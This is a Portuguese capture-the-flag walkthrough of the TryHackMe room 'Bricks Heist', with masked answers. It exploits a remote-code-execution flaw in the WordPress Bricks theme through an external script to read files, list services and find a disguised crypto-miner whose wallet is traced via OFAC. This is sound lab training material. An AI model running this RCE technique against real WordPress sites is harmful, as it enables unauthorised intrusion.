# Bricks Heist

Sala: [TryHack3M: Bricks Heist](https://tryhackme.com/room/tryhack3mbricksheist)

## Preparação

Inicie a **Lab Machine** e anote o IP exibido. Use a AttackBox ou uma máquina Linux conectada à VPN do TryHackMe. O site utiliza o nome `bricks.thm` e HTTPS. Configure `/etc/hosts` ou use `curl --resolve`, que associa o nome ao IP apenas nessa requisição:

```bash
export IP=<IP_DA_SALA>
curl -ks --resolve "bricks.thm:443:$IP" https://bricks.thm/ | head
```

Se a página mostrar o WordPress, examine o HTML até encontrar `bricksData`. O campo `nonce` desse objeto é necessário para a requisição à API do tema Bricks. Uma busca simples evita depender de um navegador:

```bash
curl -ks --resolve "bricks.thm:443:$IP" https://bricks.thm/ \
  | grep -o '"nonce":"[a-f0-9]*"' | head -1
```

## Executar um comando de prova

O endpoint `/wp-json/bricks/v1/render_element` aceita uma consulta manipulada que executa uma expressão PHP. O [script de consulta desta série](scripts/bricks_rce.py) extrai o nonce da página, constrói o corpo JSON da requisição e executa `id` no alvo. Ele não precisa abrir uma sessão interativa nem gravar arquivos no servidor.

```bash
python3 scripts/bricks_rce.py "$IP" id
```

A resposta deve incluir o usuário do servidor web. Troque `id` pelo comando necessário nas próximas etapas.

## Arquivo oculto

O diretório web é revelado na própria saída do erro de PHP: `/data/www/default`. Liste arquivos de texto nesse diretório e leia aquele cujo nome parece um identificador hexadecimal:

```bash
python3 scripts/bricks_rce.py "$IP" "find /data/www/default -maxdepth 1 -type f -name '*.txt'"
python3 scripts/bricks_rce.py "$IP" 'cat /data/www/default/<ARQUIVO_HEXADECIMAL>.txt'
```

## Processo, serviço e log

Liste os serviços em execução e procure uma descrição que remeta ao evento da sala. Consulte a unidade correspondente para ver o caminho de `ExecStart`:

```bash
python3 scripts/bricks_rce.py "$IP" 'systemctl list-units --type=service --state=running --no-pager'
python3 scripts/bricks_rce.py "$IP" 'systemctl cat <SERVICO>.service'
python3 scripts/bricks_rce.py "$IP" 'ps -eo pid,user,comm,args'
```

O arquivo de serviço aponta para um executável dentro de `/lib/NetworkManager/`, embora seu nome não corresponda a uma função normal de configuração de rede. Leia o início do arquivo vizinho com extensão `.conf`: ele registra mensagens como `Bitcoin Miner Thread Started` e contém uma linha `ID:` codificada.

```bash
python3 scripts/bricks_rce.py "$IP" 'ls -lah /lib/NetworkManager'
python3 scripts/bricks_rce.py "$IP" 'head -n 15 /lib/NetworkManager/<ARQUIVO_DE_LOG>'
```

## Carteira e atribuição

Copie somente o valor hexadecimal após `ID:`. Faça três transformações: hexadecimal para bytes, Base64 para bytes e Base64 para texto. O resultado contém dois endereços `bc1` concatenados; separe-os e identifique qual deles possui transações no explorador de blocos.

```bash
python3 - <<'PY'
from base64 import b64decode
valor = '<ID_HEXADECIMAL_DO_LOG>'
texto = b64decode(b64decode(bytes.fromhex(valor))).decode()
print(texto)
PY
```

Pesquise as transações do primeiro endereço em um explorador Bitcoin. Em uma transação, compare os endereços de entrada com a [lista de endereços de moeda digital publicada pelo OFAC em 20/02/2024](https://ofac.treasury.gov/recent-actions/20240220). A página do OFAC identifica o grupo associado ao endereço relacionado.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the content of the hidden .txt file in the web folder? | `THM{fl4...}` |
| 1 | 2 | What is the name of the suspicious process? | `nm-...` |
| 1 | 3 | What is the service name affiliated with the suspicious process? | `ubu...` |
| 1 | 4 | What is the log file name of the miner instance? | `ine...` |
| 1 | 5 | What is the wallet address of the miner instance? | `bc1...` |
| 1 | 6 | The wallet address used has been involved in transactions between wallets belonging to which threat group? | `Loc...` |

## Arquivos auxiliares

- [bricks_rce.py](scripts/bricks_rce.py) - Reproduz a execução remota de comandos.
